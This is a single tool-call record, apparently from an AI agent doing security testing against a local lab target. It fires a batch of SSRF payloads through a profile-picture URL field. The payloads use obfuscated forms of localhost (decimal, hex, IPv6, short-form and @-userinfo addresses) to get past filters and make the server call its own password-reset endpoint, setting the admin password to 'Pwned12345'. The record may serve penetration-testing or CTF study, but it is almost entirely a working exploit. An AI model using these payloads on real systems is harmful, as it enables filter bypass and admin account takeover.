# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 form 对象自动 URL 编码重发绕过批量测试","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"email":"t1@example.com","first_name":"T","last_name":"U","profile_picture_url":"{{params(url)}}"},"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Nkw.9ZWGHZgmdZ9M5goeDVNbnZdIk-o"},"keyword":"Current Profile Picture|Failed","max-body-size":200,"max-requests":6,"method":"POST","url":"http://127.0.0.1:32822/profile","variables":{"url":["http://localhost:32822/reset_password?username=admin\u0026newpassword=Pwned12345","http://2130706433:32822/reset_password?username=admin\u0026newpassword=Pwned12345","http://[::1]:32822/reset_password?username=admin\u0026newpassword=Pwned12345","http://0x7f000001:32822/reset_password?username=admin\u0026newpassword=Pwned12345","http://127.1:32822/reset_password?username=admin\u0026newpassword=Pwned12345","http://example.com@127.0.0.1:32822/reset_password?username=admin\u0026newpassword=Pwned12345"]}},"identifier":"ssrf_bypass_batch2"}
```

